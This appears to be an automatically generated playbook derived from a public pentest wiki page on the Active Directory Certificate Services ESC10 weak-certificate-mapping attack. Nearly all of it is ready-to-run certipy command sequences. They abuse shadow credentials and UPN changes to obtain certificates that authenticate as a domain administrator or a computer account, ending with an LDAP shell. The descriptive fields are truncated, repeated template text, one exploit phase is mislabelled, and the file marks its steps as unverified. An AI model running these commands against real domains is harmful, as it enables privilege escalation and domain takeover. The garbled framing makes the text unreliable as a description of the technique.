# Active Directory - Certificate ESC10

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-6ACFD160AFEFBA2A`
> Repository: swisskyrepo/InternalAllTheThings
> Original path: docs/active-directory/ad-adcs-esc10.md
> Source: https://github.com/swisskyrepo/InternalAllTheThings/blob/203bb0c0b290bf7c9158c32d43523b8d66f292c1/docs/active-directory/ad-adcs-esc10.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

Requirements: StrongCertificateBindingEnforcement = 0. Exploit:

## Concept

Requirements: StrongCertificateBindingEnforcement = 0. Exploit:

## Objective

Reproduce the documented solution for Active Directory - Certificate ESC10 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- ESC10 – Weak Certificate Mapping - StrongCertificateBindingEnforcement
- ESC10 – Weak Certificate Mapping - CertificateMappingMethods

## Phases

### exploitation: ESC10 – Weak Certificate Mapping - StrongCertificateBindingEnforcement

Requirements: StrongCertificateBindingEnforcement = 0. Exploit:

```bash
# get user hash with shadowcredentials
certipy shadow auto -username "user@domain.local" -p "password" -account admin -dc-ip {target_ip}

# change user UPN
certipy account update -username "user@domain.local" -p "password" -user admin -upn administrator -dc-ip {target_ip}

# ask for certificate
certipy req -username "admin@domain.local" -hashes "hashes" -target "{target_ip}" -ca 'DOMAIN-CA' -template 'user' -debug

# Rollback upn modification
certipy account update -username "user@domain.local" -p "password" -user admin -upn admin -dc-ip {target_ip}

# Connect with the certificate
certipy auth -pfx 'administrator.pfx' -domain "domain.local" -dc-ip {target_ip}
```

### analysis: ESC10 – Weak Certificate Mapping - CertificateMappingMethods

Requirements: CertificateMappingMethods = 0x04. Exploit:

```bash
certipy shadow auto -username "user@domain.local" -p "password" -account admin -dc-ip {target_ip}

# change user UPN to computer$
certipy account update -username "user@domain.local" -p "password" -user admin -upn 'computer$@domain.local' -dc-ip {target_ip}

# ask for certificate
certipy req -username "admin@domain.local" -hashes "3b60abbc25770511334b3829866b08f1" -target "{target_ip}" -ca 'DOMAIN-CA' -template 'user' -debug

# Rollback upn modification
certipy account update -username "user@domain.local" -p "password" -user admin -upn admin -dc-ip {target_ip}

# Connect via schannel with the certificate
certipy auth -pfx 'computer.pfx' -domain "domain.local" -dc-ip {target_ip} -ldap-shell
```

## Source

- Repository: `swisskyrepo/InternalAllTheThings`
- Path: `docs/active-directory/ad-adcs-esc10.md`
- Commit: `203bb0c0b290bf7c9158c32d43523b8d66f292c1`
- URL: https://github.com/swisskyrepo/InternalAllTheThings/blob/203bb0c0b290bf7c9158c32d43523b8d66f292c1/docs/active-directory/ad-adcs-esc10.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
